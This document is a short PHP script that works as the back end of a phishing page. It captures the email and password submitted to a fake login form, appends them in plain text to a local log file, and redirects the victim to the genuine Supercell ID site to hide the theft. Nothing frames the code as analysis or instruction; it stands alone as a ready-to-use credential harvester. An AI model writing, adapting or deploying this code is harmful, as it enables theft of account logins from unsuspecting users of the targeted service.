<?php
$logFile = 'logs.txt';
$user = $_POST['email'];
$pass = $_POST['password'];
if (!empty($user) && !empty($pass)) {
    $data = "User: $user\nPass: $pass\n\n";
    file_put_contents($logFile, $data, FILE_APPEND);
}
header("Location: https://id.supercell.com");
exit();
?>